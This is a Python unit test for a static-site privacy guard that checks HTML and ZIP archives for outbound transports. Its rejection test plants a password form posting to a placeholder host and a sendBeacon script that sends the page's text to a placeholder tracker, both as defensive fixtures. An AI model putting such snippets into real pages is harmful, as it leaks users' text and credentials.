"""Check the release guard with prohibited public transports and executable ZIPs."""
import tempfile
import unittest
from pathlib import Path
from zipfile import ZipFile
from verify_reader_privacy import verify_static_publication

POLICY = "<meta http-equiv=\"Content-Security-Policy\" content=\"connect-src 'self'; form-action 'none'; object-src 'none'; frame-src 'none'\">"

class StaticPublication(unittest.TestCase):
    def test_local_editor_and_static_archive_pass(self):
        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            (root / 'assets').mkdir()
            html = '<html><head>' + POLICY + '</head><body><textarea></textarea><form><button>Локальная проверка</button></form></body></html>'
            (root / 'index.html').write_text(html)
            with ZipFile(root / 'local.zip', 'w') as archive:
                archive.writestr('index.html', html)
            errors = []
            result = verify_static_publication(root, errors)
            self.assertEqual(errors, [])
            self.assertEqual(result['static_html_files'], 2)
    def test_form_tracker_and_server_archive_are_rejected(self):
        with tempfile.TemporaryDirectory() as folder:
            root = Path(folder)
            (root / 'assets').mkdir()
            (root / 'index.html').write_text('<html><head>' + POLICY + '</head><body><form method="post" action="https://recipient.invalid"><input type="password"></form><script>navigator.sendBeacon("https://tracker.invalid", document.body.innerText)</script></body></html>')
            with ZipFile(root / 'local.zip', 'w') as archive:
                archive.writestr('server.py', 'server code')
            errors = []
            verify_static_publication(root, errors)
            self.assertTrue(any('submission' in str(error) for error in errors))
            self.assertTrue(any('sendBeacon' in str(error) for error in errors))
            self.assertTrue(any('server.py' in str(error) for error in errors))
